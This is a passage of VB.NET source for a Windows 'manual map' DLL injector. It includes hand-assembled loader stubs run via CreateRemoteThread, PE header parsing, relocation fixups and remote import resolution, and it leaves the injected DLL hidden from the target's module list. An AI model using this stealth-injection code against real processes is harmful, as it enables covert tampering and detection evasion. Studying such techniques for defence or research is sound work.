                    TerminateThread(hThread, 0UI)
                    Return InjectionResult.Fail(
                        $"Loader stub timed out after {timeoutMs} ms.  DllMain may be blocking.")
                Case WAIT_FAILED
                    Return InjectionResult.Fail("WaitForSingleObject failed on loader stub.",
                                                 Marshal.GetLastWin32Error())
            End Select

            Dim exitCode As UInteger = 0
            If Not GetExitCodeThread(hThread, exitCode) Then
                Return InjectionResult.Fail("GetExitCodeThread failed on loader stub.",
                                             Marshal.GetLastWin32Error())
            End If

            ' DllMain returns BOOL — nonzero == TRUE.  Also catch NT status
            ' patterns (top nibble 0xC0/0x80) which indicate an exception
            ' inside the stub or DllMain.
            If (exitCode And &HFFFFFF00UI) = &HC0000000UI OrElse
               (exitCode And &HFFFFFF00UI) = &H80000000UI Then
                Return InjectionResult.Fail(
                    $"Loader stub raised NT status 0x{exitCode:X8}.  " &
                    "Likely an exception in DllMain or TLS callback — target may be destabilized.")
            End If
            If exitCode = 0UI AndAlso hdr.AddressOfEntryPoint <> 0UI Then
                Return InjectionResult.Fail(
                    "DllMain returned FALSE (DLL_PROCESS_ATTACH refused).  " &
                    "The DLL loaded but declined to initialize.")
            End If

            success = True
            AppUtils.DebugLog(
                $"ManualMap: success — DLL mapped at 0x{remoteImageBase.ToInt64():X}, " &
                "not in target's module list.", debugAction)
            Return InjectionResult.Ok(CULng(remoteImageBase.ToInt64()))

        Finally
            If hThread <> IntPtr.Zero Then CloseHandle(hThread)
            ' The stub and param blob are single-use scratch.  Free them
            ' regardless of outcome — the DLL image itself is only freed on
            ' failure (on success it stays mapped and running).
            If remoteStub <> IntPtr.Zero Then
                VirtualFreeEx(hProcess, remoteStub, 0UI, MEM_RELEASE)
            End If
            If remoteParams <> IntPtr.Zero Then
                VirtualFreeEx(hProcess, remoteParams, 0UI, MEM_RELEASE)
            End If
            If Not success AndAlso remoteImageBase <> IntPtr.Zero Then
                VirtualFreeEx(hProcess, remoteImageBase, 0UI, MEM_RELEASE)
            End If
            CloseHandle(hProcess)
        End Try
    End Function

    ' ── x64 loader stub ──────────────────────────────────────────────────────
    ' Hand-assembled to preserve invariants across the whole file:
    '   1. Optional RtlAddFunctionTable(pdata, count, base) when pdataAddr != 0
    '   2. Iterate NULL-terminated TLS callback array when tlsCallbackArrayAddr != 0,
    '      calling each as (base, DLL_PROCESS_ATTACH, NULL)
    '   3. Call DllMain(base, DLL_PROCESS_ATTACH, NULL), return its BOOL
    '
    ' rcx on entry points at MMParams (see InjectDllManualMap for layout).
    ' Reserves 38h scratch (32 shadow + 24 slack) and preserves rbx/rsi.
    ' The odd-looking 38h (not 40h) is deliberate: RSP % 16 == 8 at CreateRemoteThread
    ' entry (return-address convention), 2 pushes bring it to 8, sub 38h (56, ≡ 8 mod 16)
    ' cancels the offset — so RSP % 16 == 0 at the CALL sites below, per the Windows
    ' x64 ABI.  With 40h we'd stay at 8 and any callee that spills XMM via `movaps`
    ' would fault (as OnTls → WriteDiagLine → OutputDebugStringA does).
    ' Kept as a hex string + Convert.FromHexString because Option Strict On
    ' rejects the natural `New Byte() { &H53, &H56, ... }` initializer form
    ' (Integer→Byte narrowing).  Total = 105 bytes.
    Private ReadOnly ManualMapStubX64 As Byte() = Convert.FromHexString(
        "53" &                          ' push rbx
        "56" &                          ' push rsi
        "4883EC38" &                    ' sub rsp, 38h   (ABI-align — see comment above)
        "488BD9" &                      ' mov rbx, rcx  (save params)
        "488B4310" &                    ' mov rax, [rbx+16]     ; params.pdataAddr
        "4885C0" &                      ' test rax, rax
        "740F" &                        ' jz skip_pdata
        "488BC8" &                      ' mov rcx, rax
        "8B5318" &                      ' mov edx, [rbx+24]     ; params.pdataCount
        "4C8B03" &                      ' mov r8,  [rbx]        ; params.imageBase
        "488B4320" &                    ' mov rax, [rbx+32]     ; params.RtlAddFunctionTable
        "FFD0" &                        ' call rax
        "488B7328" &                    ' mov rsi, [rbx+40]     ; params.tlsCallbackArrayAddr
        "4885F6" &                      ' test rsi, rsi
        "741B" &                        ' jz skip_tls
        "488B06" &                      ' tls_loop: mov rax, [rsi]
        "4885C0" &                      ' test rax, rax
        "7413" &                        ' jz skip_tls
        "488B0B" &                      ' mov rcx, [rbx]        ; imageBase
        "BA01000000" &                  ' mov edx, 1            ; DLL_PROCESS_ATTACH
        "4D33C0" &                      ' xor r8, r8            ; NULL
        "FFD0" &                        ' call rax
        "4883C608" &                    ' add rsi, 8
        "EBE5" &                        ' jmp tls_loop
        "488B4308" &                    ' skip_tls: mov rax, [rbx+8]  ; params.dllMainAddr
        "4885C0" &                      ' test rax, rax
        "740F" &                        ' jz skip_dllmain (skip 15 bytes)
        "488B0B" &                      ' mov rcx, [rbx]        ; imageBase
        "BA01000000" &                  ' mov edx, 1            ; DLL_PROCESS_ATTACH
        "4D33C0" &                      ' xor r8, r8            ; NULL
        "FFD0" &                        ' call rax              ; DllMain(base, 1, NULL)
        "EB05" &                        ' jmp done (skip 5 bytes)
        "B801000000" &                  ' skip_dllmain: mov eax, 1  ; no entry → return TRUE
        "4883C438" &                    ' done: add rsp, 38h
        "5E" &                          ' pop rsi
        "5B" &                          ' pop rbx
        "C3")                           ' ret  (returns DllMain's BOOL in rax, or 1 if no entry)

    ' ── x86 loader stub ──────────────────────────────────────────────────────
    ' __stdcall entry: parameter (MMParams32 pointer) at [esp+4].  Preserves
    ' ebx/esi/edi across the call.  Simpler than the x64 counterpart in one
    ' respect — no RtlAddFunctionTable — because x86 SEH goes through the
    ' FS:0 exception-record chain, not a .pdata registration table.
    '
    '   1. Iterate NULL-terminated TLS callback array when tlsCallbackArray != 0,
    '      calling each as __stdcall(base, DLL_PROCESS_ATTACH, NULL)
    '   2. Call DllMain(base, DLL_PROCESS_ATTACH, NULL) __stdcall,
    '      return its BOOL in eax
    '
    ' MMParams32 layout (see InjectDllManualMap for the writer):
    '   +0  imageBase              (u32)
    '   +4  dllMainAddr            (u32)  — 0 if no entry point
    '   +8  tlsCallbackArrayAddr   (u32)  — 0 if no TLS directory
    '
    ' Total = 61 bytes.
    Private ReadOnly ManualMapStubX86 As Byte() = Convert.FromHexString(
        "53" &                          ' push ebx
        "56" &                          ' push esi
        "57" &                          ' push edi
        "8B5C2410" &                    ' mov ebx, [esp+16]   ; params
        "8B33" &                        ' mov esi, [ebx]      ; imageBase
        "8B7B04" &                      ' mov edi, [ebx+4]    ; dllMainAddr
        "8B4B08" &                      ' mov ecx, [ebx+8]    ; tlsCallbackArray (or 0)
        "85C9" &                        ' test ecx, ecx
        "7412" &                        ' jz dllmain (skip TLS; 18 bytes)
        "8B01" &                        ' tls_loop: mov eax, [ecx]
        "85C0" &                        ' test eax, eax
        "740C" &                        ' jz dllmain (NULL terminator; 12 bytes)
        "6A00" &                        ' push 0              ; lpReserved
        "6A01" &                        ' push 1              ; DLL_PROCESS_ATTACH
        "56" &                          ' push esi            ; base
        "FFD0" &                        ' call eax            ; __stdcall cleans stack
        "83C104" &                      ' add ecx, 4
        "EBEE" &                        ' jmp tls_loop
        "85FF" &                        ' dllmain: test edi, edi
        "7409" &                        ' jz skip_dllmain (skip 9 bytes when no entry)
        "6A00" &                        ' push 0
        "6A01" &                        ' push 1
        "56" &                          ' push esi
        "FFD7" &                        ' call edi            ; DllMain(base, 1, NULL) — __stdcall pops args
        "EB05" &                        ' jmp epilogue (skip 5 bytes)
        "B801000000" &                  ' skip_dllmain: mov eax, 1  ; no entry → return TRUE
        "5F" &                          ' epilogue: pop edi
        "5E" &                          ' pop esi
        "5B" &                          ' pop ebx
        "C20400")                       ' ret 4 — __stdcall pops the LPVOID param

    ' ── PE parsing helpers used only by the manual mapper ─────────────────────

    Private Class MMSection
        Public Property NameForLog As String = String.Empty
        Public Property VirtualAddress As UInteger
        Public Property VirtualSize As UInteger
        Public Property PointerToRawData As UInteger
        Public Property SizeOfRawData As UInteger
        Public Property Characteristics As UInteger
    End Class

    Private Class MMHeaders
        Public Property IsPe32Plus As Boolean
        Public Property Characteristics As UShort           ' IMAGE_FILE_HEADER.Characteristics
        Public Property AddressOfEntryPoint As UInteger
        Public Property ImageBase As ULong
        Public Property SizeOfImage As UInteger
        Public Property SizeOfHeaders As UInteger
        Public Property ImportDirRva As UInteger
        Public Property ImportDirSize As UInteger
        Public Property ExceptionDirRva As UInteger
        Public Property ExceptionDirSize As UInteger
        Public Property BaseRelocRva As UInteger
        Public Property BaseRelocSize As UInteger
        Public Property TlsDirRva As UInteger
        Public Property TlsDirSize As UInteger
        Public Property Sections As New List(Of MMSection)
    End Class

    Private Function MMTryParseHeaders(bytes As Byte(), ByRef out As MMHeaders, ByRef err As String) As Boolean
        out = Nothing
        err = ""
        If bytes Is Nothing OrElse bytes.Length < 64 Then
            err = "file smaller than DOS header"
            Return False
        End If
        If bytes(0) <> &H4D OrElse bytes(1) <> &H5A Then
            err = "missing 'MZ' signature"
            Return False
        End If
        Dim lfanew As Integer = MMReadInt32(bytes, &H3C)
        If lfanew < 0 OrElse lfanew + 24 > bytes.Length Then
            err = "invalid e_lfanew"
            Return False
        End If
        If MMReadUInt32(bytes, lfanew) <> &H4550UI Then     ' "PE\0\0"
            err = "missing 'PE' signature"
            Return False
        End If

        Dim h As New MMHeaders()
        Dim fileHdr As Integer = lfanew + 4
        Dim optHdr As Integer = fileHdr + 20
        Dim numSections As UShort = MMReadUInt16(bytes, fileHdr + 2)
        Dim sizeOfOptHdr As UShort = MMReadUInt16(bytes, fileHdr + 16)
        h.Characteristics = MMReadUInt16(bytes, fileHdr + 18)

        If optHdr + sizeOfOptHdr > bytes.Length Then
            err = "optional header truncated"
            Return False
        End If

        ' PE32+ (magic 0x20B) and PE32 (magic 0x10B) both go through here.
        ' The layouts diverge in a few well-defined places:
        '                                     PE32       PE32+
        '   ImageBase                          +28 (4)   +24 (8)
        '   NumberOfRvaAndSizes                +92        +108
        '   DataDirectory[0]                   +96        +112
        ' AddressOfEntryPoint, SizeOfImage, SizeOfHeaders are at the same
        ' offsets (+16, +56, +60) in both variants, so the flat fields need
        ' no branching.
        Dim magic As UShort = MMReadUInt16(bytes, optHdr)
        Select Case magic
            Case &H20BUS
                h.IsPe32Plus = True
            Case &H10BUS
                h.IsPe32Plus = False
            Case Else
                err = $"optional-header magic 0x{magic:X4} (not PE32 or PE32+)"
                Return False
        End Select

        h.AddressOfEntryPoint = MMReadUInt32(bytes, optHdr + 16)
        If h.IsPe32Plus Then
            h.ImageBase = MMReadUInt64(bytes, optHdr + 24)
        Else
            h.ImageBase = CULng(MMReadUInt32(bytes, optHdr + 28))
        End If
        h.SizeOfImage = MMReadUInt32(bytes, optHdr + 56)
        h.SizeOfHeaders = MMReadUInt32(bytes, optHdr + 60)

        ' Data directories (index 1=Import, 3=Exception, 5=BaseReloc, 9=TLS).
        Dim numDirsOff As Integer = If(h.IsPe32Plus, optHdr + 108, optHdr + 92)
        Dim dataDirBase As Integer = If(h.IsPe32Plus, optHdr + 112, optHdr + 96)
        Dim numDataDirs As UInteger = MMReadUInt32(bytes, numDirsOff)
        If numDataDirs > 1UI AndAlso dataDirBase + 1 * 8 + 8 <= bytes.Length Then
            h.ImportDirRva = MMReadUInt32(bytes, dataDirBase + 1 * 8)
            h.ImportDirSize = MMReadUInt32(bytes, dataDirBase + 1 * 8 + 4)
        End If
        If numDataDirs > 3UI AndAlso dataDirBase + 3 * 8 + 8 <= bytes.Length Then
            h.ExceptionDirRva = MMReadUInt32(bytes, dataDirBase + 3 * 8)
            h.ExceptionDirSize = MMReadUInt32(bytes, dataDirBase + 3 * 8 + 4)
        End If
        If numDataDirs > 5UI AndAlso dataDirBase + 5 * 8 + 8 <= bytes.Length Then
            h.BaseRelocRva = MMReadUInt32(bytes, dataDirBase + 5 * 8)
            h.BaseRelocSize = MMReadUInt32(bytes, dataDirBase + 5 * 8 + 4)
        End If
        If numDataDirs > 9UI AndAlso dataDirBase + 9 * 8 + 8 <= bytes.Length Then
            h.TlsDirRva = MMReadUInt32(bytes, dataDirBase + 9 * 8)
            h.TlsDirSize = MMReadUInt32(bytes, dataDirBase + 9 * 8 + 4)
        End If

        ' Section table lives immediately after the optional header (per FileHeader.SizeOfOptionalHeader)
        Dim secStart As Integer = optHdr + sizeOfOptHdr
        If secStart + CInt(numSections) * 40 > bytes.Length Then
            err = "section table truncated"
            Return False
        End If
        For i As Integer = 0 To CInt(numSections) - 1
            Dim off As Integer = secStart + i * 40
            Dim s As New MMSection() With {
                .NameForLog = Text.Encoding.ASCII.GetString(bytes, off, 8).TrimEnd(ChrW(0)),
                .VirtualSize = MMReadUInt32(bytes, off + 8),
                .VirtualAddress = MMReadUInt32(bytes, off + 12),
                .SizeOfRawData = MMReadUInt32(bytes, off + 16),
                .PointerToRawData = MMReadUInt32(bytes, off + 20),
                .Characteristics = MMReadUInt32(bytes, off + 36)
            }
            h.Sections.Add(s)
        Next
        out = h
        Return True
    End Function

    ' Applies base-relocation fixups to `image` in place.  Delta is the
    ' difference between the actual remote base and the preferred base
    ' encoded in the PE.
    '   IMAGE_REL_BASED_ABSOLUTE (0) — padding, silently skipped.
    '   IMAGE_REL_BASED_HIGHLOW  (3) — 4-byte fix (PE32 payloads).
    '   IMAGE_REL_BASED_DIR64    (10) — 8-byte fix (PE32+ payloads).
    ' Any other type is treated as an error rather than silently ignored.
    Private Function MMApplyRelocations(image As Byte(),
                                         hdr As MMHeaders,
                                         delta As Long,
                                         ByRef err As String) As Boolean
        err = ""
        If hdr.BaseRelocRva = 0UI OrElse hdr.BaseRelocSize = 0UI Then
            ' PE has no reloc directory.  If delta != 0 the image cannot be
            ' safely rebased; refuse rather than crash the target on first call.
            If delta <> 0 Then
                err = "image has no base-relocation directory but must be rebased"
                Return False
            End If
            Return True
        End If

        Dim tableOff As Integer = CInt(hdr.BaseRelocRva)
        Dim tableEnd As Integer = tableOff + CInt(hdr.BaseRelocSize)
        If tableEnd > image.Length Then
            err = "reloc directory extends past image"
            Return False
        End If

        Dim pos As Integer = tableOff
        While pos + 8 <= tableEnd
            Dim pageRva As UInteger = MMReadUInt32(image, pos)
            Dim blockSize As UInteger = MMReadUInt32(image, pos + 4)
            If blockSize < 8UI OrElse pos + CInt(blockSize) > tableEnd Then
                Exit While
            End If
            Dim entryCount As Integer = CInt((blockSize - 8UI) \ 2UI)
            Dim entryOff As Integer = pos + 8
            For i As Integer = 0 To entryCount - 1
                Dim ent As UShort = MMReadUInt16(image, entryOff + i * 2)
                Dim relType As Integer = (ent >> 12) And &HF
                Dim relOff As Integer = ent And &HFFF
                Dim target As Integer = CInt(pageRva) + relOff
                Select Case relType
                    Case 0
                        ' IMAGE_REL_BASED_ABSOLUTE — padding, skip.
                    Case 3
                        ' IMAGE_REL_BASED_HIGHLOW — patch a 32-bit VA (PE32).
                        If target < 0 OrElse target + 4 > image.Length Then
                            err = $"reloc target 0x{target:X} outside image"
                            Return False
                        End If
                        Dim v32 As UInteger = MMReadUInt32(image, target)
                        MMWriteUInt32(image, target, CUInt(CLng(v32) + delta))
                    Case 10
                        ' IMAGE_REL_BASED_DIR64 — patch a 64-bit VA (PE32+).
                        If target < 0 OrElse target + 8 > image.Length Then
                            err = $"reloc target 0x{target:X} outside image"
                            Return False
                        End If
                        Dim v As ULong = MMReadUInt64(image, target)
                        MMWriteUInt64(image, target, CULng(CLng(v) + delta))
                    Case Else
                        err = $"unsupported relocation type {relType} at 0x{target:X}"
                        Return False
                End Select
            Next
            pos += CInt(blockSize)
        End While
        Return True
    End Function

    ' Walks IMAGE_IMPORT_DESCRIPTOR entries and rewrites each IAT slot with
    ' the target-remote address resolved via MMResolveExport, which chases
    ' forwarders that GetRemoteFunctionAddress alone can't see.  Every
    ' imported module (or its forwarder target) must already be loaded in
    ' the target; otherwise this fails with the missing name.  Both
    ' by-name and by-ordinal thunks are handled.
    Private Function MMResolveImports(processId As Integer,
                                       image As Byte(),
                                       hdr As MMHeaders,
                                       ByRef err As String,
                                       debugAction As Action(Of String)) As Boolean
        err = ""
        If hdr.ImportDirRva = 0UI OrElse hdr.ImportDirSize = 0UI Then Return True

        Const IMAGE_ORDINAL_FLAG64 As ULong = &H8000000000000000UL
        Const IMAGE_ORDINAL_FLAG32 As UInteger = &H80000000UI
        Const DESC_SIZE As Integer = 20

        ' IAT slot width and ordinal-flag bit follow payload bitness.  PE32
        ' walks the same descriptor / lookup / IAT layout as PE32+ but with
        ' 4-byte thunks instead of 8-byte.  The by-name RVA is 31 bits on
        ' x86, 63 bits on x64 — both live in the low half of the slot, so
        ' AND-masking with the ordinal-flag off gives the correct value.
        Dim slotSize As Integer = If(hdr.IsPe32Plus, 8, 4)

        ' preferBitness disambiguates ntdll (the only DLL that appears twice
        ' in a WOW64 process).  For a PE32 payload we MUST pick the 32-bit
        ' ntdll — its exports live at RVAs that only make sense with the
        ' 32-bit base, and any VA we hand out has to fit below 4 GB.
        Dim preferBitness As Integer = If(hdr.IsPe32Plus, 64, 32)

        ' Per-DLL forwarder tables are populated lazily on the first miss for
        ' each DLL and reused for the remaining imports from that DLL.
        Dim forwarderCache As New Dictionary(Of String, Dictionary(Of String, String))(StringComparer.OrdinalIgnoreCase)

        Dim descOff As Integer = CInt(hdr.ImportDirRva)
        While descOff + DESC_SIZE <= image.Length
            Dim origFirstThunk As UInteger = MMReadUInt32(image, descOff)
            Dim nameRva As UInteger = MMReadUInt32(image, descOff + 12)
            Dim firstThunk As UInteger = MMReadUInt32(image, descOff + 16)
            ' Terminator: an all-zero descriptor.
            If origFirstThunk = 0UI AndAlso nameRva = 0UI AndAlso firstThunk = 0UI Then Exit While

            Dim dllName As String = MMReadAsciiZ(image, CInt(nameRva))
            If String.IsNullOrEmpty(dllName) Then
                err = $"import descriptor at 0x{descOff:X} has empty DLL name"
                Return False
            End If

            ' Some packers set OriginalFirstThunk = 0 and reuse FirstThunk
            ' as both the lookup table and IAT.  In that case we read names
            ' out of the IAT itself before overwriting each slot.
            Dim lookupTable As UInteger = If(origFirstThunk <> 0UI, origFirstThunk, firstThunk)
            Dim iatSlotRva As UInteger = firstThunk
            Dim lookupOff As Integer = CInt(lookupTable)
            Dim iatOff As Integer = CInt(iatSlotRva)

            AppUtils.DebugLog("ManualMap", $"resolving imports from '{dllName}'...", debugAction)

            While lookupOff + slotSize <= image.Length
                Dim entry As ULong
                Dim isOrdinal As Boolean
                Dim byNameRva As Integer
                Dim ord As UInteger

                If hdr.IsPe32Plus Then
                    entry = MMReadUInt64(image, lookupOff)
                    If entry = 0UL Then Exit While
                    isOrdinal = (entry And IMAGE_ORDINAL_FLAG64) <> 0UL
                    ord = CUInt(entry And &HFFFFUL)
                    byNameRva = CInt(entry And &HFFFFFFFFUL)
                Else
                    Dim entry32 As UInteger = MMReadUInt32(image, lookupOff)
                    If entry32 = 0UI Then Exit While
                    isOrdinal = (entry32 And IMAGE_ORDINAL_FLAG32) <> 0UI
                    ord = entry32 And &HFFFFUI
                    byNameRva = CInt(entry32 And &H7FFFFFFFUI)
                End If

                Dim resolved As IntPtr
                If isOrdinal Then
                    resolved = MMResolveExport(processId, dllName, "#" & ord, forwarderCache, debugAction, preferBitness:=preferBitness)
                    If resolved = IntPtr.Zero Then
                        err = $"could not resolve ordinal #{ord} in '{dllName}' (dep not loaded in target?)"
                        Return False
                    End If
                Else
                    ' IMAGE_IMPORT_BY_NAME: WORD Hint; CHAR Name[]
                    If byNameRva + 2 > image.Length Then
                        err = $"IMAGE_IMPORT_BY_NAME at 0x{byNameRva:X} outside image"
                        Return False
                    End If
                    Dim funcName As String = MMReadAsciiZ(image, byNameRva + 2)
                    resolved = MMResolveExport(processId, dllName, funcName, forwarderCache, debugAction, preferBitness:=preferBitness)
                    If resolved = IntPtr.Zero Then
                        err = $"could not resolve {dllName}!{funcName} (dep not loaded in target?)"
                        Return False
                    End If
                End If

                If hdr.IsPe32Plus Then
                    MMWriteUInt64(image, iatOff, CULng(resolved.ToInt64()))
                Else
                    MMWriteUInt32(image, iatOff, CUInt(resolved.ToInt64() And &HFFFFFFFFL))
                End If
                lookupOff += slotSize
                iatOff += slotSize
            End While

            descOff += DESC_SIZE
        End While
        Return True
    End Function

    ' Two-stage export resolver:
    '   1. Try GetRemoteFunctionAddress — succeeds for concrete (non-forwarded)
    '      exports.
    '   2. On miss, look the name up in the DLL's forwarder table (parsed
    '      lazily and cached).  If it forwards to "TargetDll.TargetFunc",
    '      recurse against that target.
    '
    ' Needed because GetRemoteFunctionAddress → GetDllExportedFunctions
    ' intentionally drops forwarders; on modern Windows, kernel32.dll
    ' forwards a large set of user-visible APIs (InitializeSListHead,
    ' EncodePointer, most of the interlocked family, etc.) to ntdll, and
    ' many others to kernelbase.  A depth cap guards against pathological
    ' forwarder cycles.
    Private Function MMResolveExport(processId As Integer,
                                      dllName As String,
                                      funcName As String,
                                      forwarderCache As Dictionary(Of String, Dictionary(Of String, String)),
                                      debugAction As Action(Of String),
                                      Optional depth As Integer = 0,
                                      Optional preferBitness As Integer = 0) As IntPtr

        If depth > 8 Then
            AppUtils.DebugLog(
                $"MMResolveExport: forwarder chain too deep at {dllName}!{funcName}", debugAction)
            Return IntPtr.Zero
        End If

        Dim addr As IntPtr = GetRemoteFunctionAddress(processId, dllName, funcName, debugAction, preferBitness)
        If addr <> IntPtr.Zero Then Return addr

        ' ── API set fallback ──────────────────────────────────────────────
        ' api-ms-* / ext-ms-* names are virtual DLLs the loader collapses to a
        ' concrete host at process load time; they never appear in the target's
        ' PEB.Ldr, so GetRemoteFunctionAddress always misses.  The mapping is
        ' technically discoverable through the ApiSetMap schema in the PEB,
        ' but for the categories a typical DLL imports, a simple prefix
        ' lookup covers the space.  We recurse (bumping depth) so the host
        ' can itself be a forwarder into ntdll if needed.
        Dim isApiSet As Boolean =
            dllName.StartsWith("api-ms-", StringComparison.OrdinalIgnoreCase) OrElse
            dllName.StartsWith("ext-ms-", StringComparison.OrdinalIgnoreCase)
        If isApiSet Then
            Dim host As String = MMApiSetHostFor(dllName)
            If Not String.IsNullOrEmpty(host) Then
                AppUtils.DebugLog(
                    $"MMResolveExport: api-set {dllName} → host {host} for '{funcName}'", debugAction)
                Dim hosted = MMResolveExport(processId, host, funcName, forwarderCache, debugAction, depth + 1, preferBitness)
                If hosted <> IntPtr.Zero Then Return hosted
            End If
        End If

        Dim fwdMap As Dictionary(Of String, String) = Nothing
        If Not forwarderCache.TryGetValue(dllName, fwdMap) Then
            fwdMap = MMLoadForwarderTable(processId, dllName, debugAction, preferBitness)
            forwarderCache(dllName) = fwdMap
        End If

        Dim fwdTarget As String = Nothing
        If Not fwdMap.TryGetValue(funcName, fwdTarget) Then Return IntPtr.Zero

        ' Forwarder string: "TargetDll.TargetFunc" or "TargetDll.#Ordinal".
        ' Split on the LAST dot in case the target DLL is API-set-styled
        ' (e.g. "api-ms-win-core-io-l1-1-0.CreateFileA").
        Dim dotIdx As Integer = fwdTarget.LastIndexOf("."c)
        If dotIdx <= 0 OrElse dotIdx >= fwdTarget.Length - 1 Then
            AppUtils.DebugLog(
                $"MMResolveExport: unparseable forwarder '{fwdTarget}' from {dllName}!{funcName}", debugAction)
            Return IntPtr.Zero
        End If
        Dim targetDll As String = fwdTarget.Substring(0, dotIdx)
        Dim targetFunc As String = fwdTarget.Substring(dotIdx + 1)
        If Not targetDll.EndsWith(".dll", StringComparison.OrdinalIgnoreCase) Then
            targetDll &= ".dll"
        End If

        AppUtils.DebugLog(
            $"MMResolveExport: forwarder {dllName}!{funcName} → {targetDll}!{targetFunc}", debugAction)
        Return MMResolveExport(processId, targetDll, targetFunc, forwarderCache, debugAction, depth + 1, preferBitness)
    End Function

    ' Prefix-based API-set → host DLL routing.  Every host on this list is a
    ' Windows-shipped module that's resident in essentially every process
    ' — no separate module-presence check needed.  UCRT is the big one for
    ' most C/C++ DLLs; the -core-* family covers the base Win32 surface that
    ' now lives in kernelbase; -eventing and -security are the other two
    ' likely groups.  Return "" when no host match — MMResolveExport then
    ' falls through to its forwarder-table pass.
    Private Function MMApiSetHostFor(apiSetName As String) As String
        Dim n As String = apiSetName.ToLowerInvariant()
        If n.StartsWith("api-ms-win-crt-") Then Return "ucrtbase.dll"
        If n.StartsWith("api-ms-win-core-") Then Return "kernelbase.dll"
        If n.StartsWith("api-ms-win-eventing-") Then Return "kernelbase.dll"
        If n.StartsWith("api-ms-win-security-") Then Return "kernelbase.dll"
        If n.StartsWith("api-ms-win-service-") Then Return "sechost.dll"
        If n.StartsWith("ext-ms-win-") Then Return "kernelbase.dll"
        Return String.Empty
    End Function

    ' Parses `dllName`'s export directory, keeping only FORWARDED exports,
    ' and returns { exportName → "TargetDll.TargetFunc" }.  Returns an
    ' empty map for DLLs that have no forwarders or that we can't locate
    ' on disk.  Cheap enough per DLL that no on-disk cache is warranted;
    ' MMResolveExport keeps the results per import-resolution pass.
    Private Function MMLoadForwarderTable(processId As Integer,
                                           dllName As String,
                                           debugAction As Action(Of String),
                                           Optional preferBitness As Integer = 0
                                           ) As Dictionary(Of String, String)
        Dim map As New Dictionary(Of String, String)(StringComparer.Ordinal)
        Dim dllPath As String = GetRemoteModulePath(processId, dllName, debugAction, preferBitness)
        If String.IsNullOrEmpty(dllPath) OrElse Not System.IO.File.Exists(dllPath) Then
            Return map
        End If

        Dim pe = PeInspector.ParsePe(dllPath)
        If pe Is Nothing OrElse Not pe.IsValidPe Then Return map
        If pe.DataDirectories.Count = 0 Then Return map
        Dim exportDirVa As UInteger = pe.DataDirectories(0).VirtualAddress
        Dim exportDirSize As UInteger = pe.DataDirectories(0).Size
        If exportDirVa = 0UI OrElse exportDirSize = 0UI Then Return map
        Dim exportDirEnd As UInteger = exportDirVa + exportDirSize

        Dim expDirOff As Integer = pe.RvaToOffset(exportDirVa)
        If expDirOff < 0 OrElse expDirOff + 40 > pe.FileBytes.Length Then Return map

        Dim data As Byte() = pe.FileBytes
        Dim numberOfNames As UInteger = BitConverter.ToUInt32(data, expDirOff + 24)
        Dim addressOfFunctions As UInteger = BitConverter.ToUInt32(data, expDirOff + 28)
        Dim addressOfNames As UInteger = BitConverter.ToUInt32(data, expDirOff + 32)
        Dim addressOfNameOrdinals As UInteger = BitConverter.ToUInt32(data, expDirOff + 36)

        Dim funcTableOff As Integer = pe.RvaToOffset(addressOfFunctions)
        Dim nameTableOff As Integer = pe.RvaToOffset(addressOfNames)
        Dim ordTableOff As Integer = pe.RvaToOffset(addressOfNameOrdinals)
        If funcTableOff < 0 OrElse nameTableOff < 0 OrElse ordTableOff < 0 Then Return map

        For i As Integer = 0 To CInt(Math.Min(numberOfNames, 65535UI)) - 1
            Try
                Dim nameRva As UInteger = BitConverter.ToUInt32(data, nameTableOff + i * 4)
                Dim nameOff As Integer = pe.RvaToOffset(nameRva)
                If nameOff < 0 OrElse nameOff >= data.Length Then Continue For
                Dim nameEnd As Integer = nameOff
                While nameEnd < data.Length AndAlso data(nameEnd) <> 0 AndAlso nameEnd - nameOff < 512
                    nameEnd += 1
                End While
                Dim exportName As String = Text.Encoding.ASCII.GetString(data, nameOff, nameEnd - nameOff)
                If exportName.Length = 0 Then Continue For

                Dim ordSlot As UShort = BitConverter.ToUInt16(data, ordTableOff + i * 2)
                Dim funcRvaPos As Integer = funcTableOff + CInt(ordSlot) * 4
                If funcRvaPos + 4 > data.Length Then Continue For
                Dim funcRva As UInteger = BitConverter.ToUInt32(data, funcRvaPos)
                If funcRva < exportDirVa OrElse funcRva >= exportDirEnd Then Continue For

                Dim fwdOff As Integer = pe.RvaToOffset(funcRva)
                If fwdOff < 0 OrElse fwdOff >= data.Length Then Continue For
                Dim fwdEnd As Integer = fwdOff
                While fwdEnd < data.Length AndAlso data(fwdEnd) <> 0 AndAlso fwdEnd - fwdOff < 512
                    fwdEnd += 1
                End While
                map(exportName) = Text.Encoding.ASCII.GetString(data, fwdOff, fwdEnd - fwdOff)
            Catch
                Continue For
            End Try
        Next

        AppUtils.DebugLog("ManualMap", $"MMLoadForwarderTable:{dllName} has {map.Count} forwarder(s)", debugAction)
        Return map
    End Function

    ' Section characteristics → VirtualProtect flag.  Reads only the R/W/X
    ' bits; ignores IMAGE_SCN_MEM_NOT_CACHED / MEM_NOT_PAGED / etc. because
    ' those are process-wide policy hints VirtualProtectEx doesn't accept
    ' in flNewProtect.
    Private Function MMSectionProtection(characteristics As UInteger) As UInteger
        Dim canExec As Boolean = (characteristics And IMAGE_SCN_MEM_EXECUTE) <> 0UI
        Dim canRead As Boolean = (characteristics And IMAGE_SCN_MEM_READ) <> 0UI
        Dim canWrite As Boolean = (characteristics And IMAGE_SCN_MEM_WRITE) <> 0UI
        If canExec AndAlso canRead AndAlso canWrite Then Return PAGE_EXECUTE_READWRITE
        If canExec AndAlso canRead Then Return PAGE_EXECUTE_READ
        If canExec AndAlso canWrite Then Return PAGE_EXECUTE_READWRITE
        If canExec Then Return PAGE_EXECUTE
        If canRead AndAlso canWrite Then Return PAGE_READWRITE
        If canRead Then Return PAGE_READONLY
        If canWrite Then Return PAGE_READWRITE
        Return PAGE_NOACCESS
    End Function

    ' ── Small binary read/write helpers, little-endian ────────────────────────
    Private Function MMReadUInt16(b As Byte(), off As Integer) As UShort
        Return CUShort(b(off)) Or (CUShort(b(off + 1)) << 8)
    End Function
    Private Function MMReadInt32(b As Byte(), off As Integer) As Integer
        Return BitConverter.ToInt32(b, off)
    End Function
    Private Function MMReadUInt32(b As Byte(), off As Integer) As UInteger
        Return BitConverter.ToUInt32(b, off)
    End Function
    Private Function MMReadUInt64(b As Byte(), off As Integer) As ULong
        Return BitConverter.ToUInt64(b, off)
    End Function
    Private Sub MMWriteUInt32(b As Byte(), off As Integer, value As UInteger)
        Buffer.BlockCopy(BitConverter.GetBytes(value), 0, b, off, 4)
    End Sub
    Private Sub MMWriteUInt64(b As Byte(), off As Integer, value As ULong)
